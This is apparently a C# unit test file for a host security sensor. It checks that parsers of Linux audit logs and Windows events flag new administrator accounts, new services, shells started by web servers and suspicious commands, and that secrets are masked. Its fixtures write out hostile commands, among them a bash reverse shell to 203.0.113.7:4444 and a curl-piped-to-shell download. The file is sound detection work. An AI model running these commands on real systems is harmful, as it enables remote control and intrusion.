using Secuvara.Sensor.Parsing;

namespace Secuvara.UnitTests.Parsing;

public sealed class HostEventParserTests
{
    private static readonly DateTimeOffset s_time = new(2026, 1, 1, 12, 0, 0, TimeSpan.Zero);

    [Theory]
    [InlineData("add 'mallory' to group 'sudo'", "mallory", null)]
    [InlineData("add 'mallory' to group 'wheel'", "mallory", null)]
    [InlineData("user mallory added by anna to group sudo", "mallory", "anna")]
    [InlineData("new user: name=toor, UID=0, GID=0, home=/root, shell=/bin/sh, from=/dev/pts/0", "toor", null)]
    [InlineData("change user 'mallory' UID from '1001' to '0'", "mallory", null)]
    public void Finds_new_administrators_on_Linux(string message, string account, string? by) =>
        Assert.Equal(new NewAdministrator(account, by), AccountMessageParser.Parse(message));

    [Theory]
    [InlineData("add 'mallory' to group 'printers'")]
    [InlineData("add 'mallory' to shadow group 'sudo'")]
    [InlineData("user mallory removed by anna from group sudo")]
    [InlineData("new user: name=mallory, UID=1001, GID=1001, home=/home/mallory, shell=/bin/sh, from=none")]
    [InlineData("change user 'mallory' UID from '1001' to '1000'")]
    public void Ignores_other_changes_of_accounts(string message) => Assert.Null(AccountMessageParser.Parse(message));

    [Theory]
    [InlineData(4732, "S-1-5-32-544")]
    [InlineData(4728, "S-1-5-21-1-2-3-512")]
    [InlineData(4756, "S-1-5-21-1-2-3-519")]
    public void Finds_new_administrators_on_Windows(int id, string group)
    {
        var added = WindowsSecurityEventParser.Parse(GroupChange(id, group), sid => sid == "S-1-5-21-9" ? @"SHOP\mallory" : null)!;

        Assert.Equal("account.administrator-added", added.Type);
        Assert.Equal(("anna", @"SHOP\mallory"), (added.User, added.Target));
        Assert.Contains(@"SHOP\mallory", added.Excerpt, StringComparison.Ordinal);
    }

    [Fact]
    public void An_account_without_a_name_is_shown_by_its_number() =>
        Assert.Equal("S-1-5-21-9", WindowsSecurityEventParser.Parse(GroupChange(4732, "S-1-5-32-544"))!.Target);

    [Theory]
    [InlineData(4732, "S-1-5-32-555")]
    [InlineData(4728, "S-1-5-21-1-2-3-513")]
    public void Ignores_ordinary_groups_on_Windows(int id, string group) =>
        Assert.Null(WindowsSecurityEventParser.Parse(GroupChange(id, group)));

    [Fact]
    public void Finds_new_services()
    {
        var added = WindowsServiceEventParser.Parse(
            Service("Updater", @"C:\Temp\x.exe -password hunter2", "S-1-5-21-9"), _ => @"SHOP\anna")!;

        Assert.Equal(("host.service-added", "Updater", @"SHOP\anna"), (added.Type, added.Target, added.User));
        Assert.Contains(@"C:\Temp\x.exe", added.Excerpt, StringComparison.Ordinal);
        Assert.DoesNotContain("hunter2", added.Excerpt, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData(@"\SystemRoot\System32\drivers\vmusb.sys")]
    [InlineData("\"C:\\Program Files\\WindowsApps\\Claude_1.0\\app\\svc.exe\"")]
    [InlineData("\"C:\\Program Files\\Secuvara\\secuvara-server.exe\"")]
    public void Ignores_drivers_store_apps_and_itself(string path) =>
        Assert.Null(WindowsServiceEventParser.Parse(Service("X", path, "S-1-5-18"), _ => null, @"C:\Program Files\Secuvara\"));

    [Fact]
    public void A_service_with_the_same_name_as_ours_is_still_reported() =>
        Assert.NotNull(WindowsServiceEventParser.Parse(
            Service("SecuvaraServer", @"C:\Temp\x.exe", "S-1-5-18"), _ => null, @"C:\Program Files\Secuvara\"));

    [Fact]
    public void Finds_a_command_line_below_IIS()
    {
        var started = WindowsProcessEventParser.Parse(
            Process(@"C:\Windows\System32\cmd.exe", @"C:\Windows\System32\inetsrv\w3wp.exe", "cmd /c whoami"))!;

        Assert.Equal(("process.web-server-shell", "DefaultAppPool"), (started.Type, started.User));
        Assert.Contains("cmd /c whoami", started.Excerpt, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData(@"C:\Windows\System32\cmd.exe", @"C:\Windows\explorer.exe")]
    [InlineData(@"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe", @"C:\Windows\System32\inetsrv\w3wp.exe")]
    public void Ignores_other_programs(string program, string parent) =>
        Assert.Null(WindowsProcessEventParser.Parse(Process(program, parent, "x")));

    [Fact]
    public void Finds_a_command_line_below_a_web_server_on_Linux()
    {
        var started = Audit(Syscall(), Command("sh", "-c", "id; password=hunter2"));

        Assert.Equal(("process.web-server-shell", "www-data", "/usr/bin/dash"), (started!.Type, started.User, started.Target));
        Assert.Equal(DateTimeOffset.FromUnixTimeMilliseconds(1767268800123), started.OccurredAtUtc);
        Assert.Contains("sh -c id;", started.Excerpt, StringComparison.Ordinal);
        Assert.DoesNotContain("hunter2", started.Excerpt, StringComparison.Ordinal);
    }

    [Fact]
    public void Ignores_mail_that_a_website_sends() =>
        Assert.Null(Audit(Syscall(), Command("sh", "-c", "/usr/sbin/sendmail -t -i")));

    [Fact]
    public void A_command_behind_the_mail_is_not_ignored() =>
        Assert.NotNull(Audit(Syscall(), Command("sh", "-c", "/usr/sbin/sendmail -t -i; id")));

    [Fact]
    public void A_reverse_shell_in_the_web_server_is_reported() =>
        Assert.Equal(
            CollectedEventTypes.SuspiciousCommand,
            Audit(Syscall(), Command("bash", "-c", "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1"))!.Type);

    [Fact]
    public void A_download_piped_to_a_shell_is_reported() =>
        Assert.Equal(
            CollectedEventTypes.SuspiciousCommand,
            Audit(Syscall(), Command("sh", "-c", "curl http://203.0.113.7/a.sh | sh"))!.Type);

    [Fact]
    public void A_plain_shell_the_web_server_started_is_still_reported_as_a_shell() =>
        Assert.Equal(CollectedEventTypes.WebServerShell, Audit(Syscall(), Command("sh", "-c", "id"))!.Type);

    [Fact]
    public void An_ordinary_download_by_the_web_server_is_ignored() =>
        Assert.Null(Audit(
            Syscall().Replace("/usr/bin/dash", "/usr/bin/curl", StringComparison.Ordinal),
            Command("curl", "-s", "-o", "/var/www/cache/feed.xml", "https://api.example.com/feed")));

    // A job of cron or an administrator who uses the account has a login of its own.
    [Theory]
    [InlineData("auid=4294967295", "auid=33")]
    [InlineData("secuvara-web", "another")]
    [InlineData("/usr/bin/dash", "/usr/bin/convert")]
    [InlineData("success=yes", "success=no")]
    public void Ignores_programs_that_a_web_server_did_not_start_as_a_shell(string text, string replacement) =>
        Assert.Null(Audit(Syscall().Replace(text, replacement, StringComparison.Ordinal), Command("sh", "-c", "id")));

    [Fact]
    public void Other_audit_records_are_understood_but_ignored()
    {
        var parser = new AuditLogParser(_ => null);

        Assert.True(parser.IsIrrelevant("type=USER_LOGIN msg=audit(1767268800.123:7): pid=1 uid=0"));
        Assert.False(parser.IsIrrelevant("something else"));
    }

    [Theory]
    [InlineData("curl -u anna:hunter2 http://x", "curl -u *** http://x")]
    [InlineData("tool --password hunter2 --verbose", "tool --password *** --verbose")]
    [InlineData("tool /p:hunter2", "tool /p:hunter2")]
    [InlineData("API_KEY=hunter2 run", "API_KEY=*** run")]
    [InlineData("curl https://anna:hunter2@host/x", "curl https://***@host/x")]
    public void Secrets_in_commands_are_masked(string command, string masked) =>
        Assert.Equal(masked, CommandText.Mask(command));

    private static CollectedEvent? Audit(params string[] lines)
    {
        var parser = new AuditLogParser(id => id == "33" ? "www-data" : null);
        return lines.Select((line, i) => parser.Parse(line, $"{i}")).LastOrDefault(e => e is not null);
    }

    private static string Syscall() =>
        "type=SYSCALL msg=audit(1767268800.123:456): arch=c000003e syscall=59 success=yes exit=0 a0=1 items=2 ppid=10 "
        + "pid=11 auid=4294967295 uid=33 gid=33 euid=33 tty=(none) ses=4294967295 comm=\"sh\" exe=\"/usr/bin/dash\" "
        + "subj=unconfined key=\"secuvara-web\"\u001dARCH=x86_64 SYSCALL=execve AUID=\"unset\" UID=\"www-data\"";

    // The kernel writes arguments with spaces as hexadecimal digits.
    private static string Command(params string[] arguments) =>
        $"type=EXECVE msg=audit(1767268800.123:456): argc={arguments.Length} " + string.Join(' ', arguments.Select((a, i) =>
            a.Contains(' ', StringComparison.Ordinal)
                ? $"a{i}={Convert.ToHexString(System.Text.Encoding.UTF8.GetBytes(a))}"
                : $"a{i}=\"{a}\""));

    private static string GroupChange(int id, string group) => Event(id, "Security", "S-1-5-18", $"""
        <Data Name="MemberName">-</Data><Data Name="MemberSid">S-1-5-21-9</Data>
        <Data Name="TargetUserName">Administrators</Data><Data Name="TargetSid">{group}</Data>
        <Data Name="SubjectUserName">anna</Data>
        """);

    private static string Service(string name, string path, string user) => Event(7045, "System", user, $"""
        <Data Name="ServiceName">{name}</Data><Data Name="ImagePath">{path}</Data>
        <Data Name="ServiceType">kullanıcı modu hizmet</Data><Data Name="AccountName">LocalSystem</Data>
        """);

    private static string Process(string program, string parent, string command) => Event(4688, "Security", "S-1-5-18", $"""
        <Data Name="SubjectUserName">DefaultAppPool</Data><Data Name="NewProcessName">{program}</Data>
        <Data Name="CommandLine">{command}</Data><Data Name="ParentProcessName">{parent}</Data>
        """);

    private static string Event(int id, string channel, string user, string data) => $"""
        <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
          <System>
            <EventID>{id}</EventID><TimeCreated SystemTime="{s_time:O}" /><EventRecordID>1</EventRecordID>
            <Channel>{channel}</Channel><Security UserID="{user}" />
          </System>
          <EventData>{data}</EventData>
        </Event>
        """;
}
